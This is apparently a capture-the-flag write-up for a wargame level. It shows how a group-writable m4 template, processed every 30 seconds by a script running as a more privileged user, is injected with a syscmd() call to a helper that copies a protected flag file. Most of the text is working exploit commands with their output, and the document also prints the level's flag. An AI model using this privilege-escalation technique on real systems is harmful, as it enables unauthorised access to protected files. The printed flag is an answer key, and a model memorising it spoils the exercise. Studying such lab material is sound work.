# level04

Flag: `ne2searoevaevoem4ov4ar8ap`

**Step 1.** See how the service builds the config:

```bash
grep -n 'm4 ' /opt/snowcrash/level04/babel.sh
systemctl list-timers babel.timer
```

**What we find.** `babel.sh` runs as `flag04` every 30 seconds and simply
does `m4 "$TEMPLATE" > "$OUTPUT_CONF"`. GNU m4 provides `syscmd()`, which
shells out at parse time.

**Step 2.** Check the template:

```bash
ls -la /var/lib/babel/templates/template.m4
# -rw-rw-r-- flag04:babel
id
```

Group `babel` has write access, and we are in it.

**Step 3.** Drop a helper and append a `syscmd(...)` line to the
template. Using a bare path in the macro avoids all quoting problems:

```bash
cat > /tmp/pwn.sh <<'EOF'
#!/bin/sh
cat /home/flag04/.flag > /tmp/f04
chmod 644 /tmp/f04
EOF
chmod +x /tmp/pwn.sh

printf '\nsyscmd(/tmp/pwn.sh)dnl\n' >> /var/lib/babel/templates/template.m4
sleep 35
cat /tmp/f04
# ne2searoevaevoem4ov4ar8ap
```
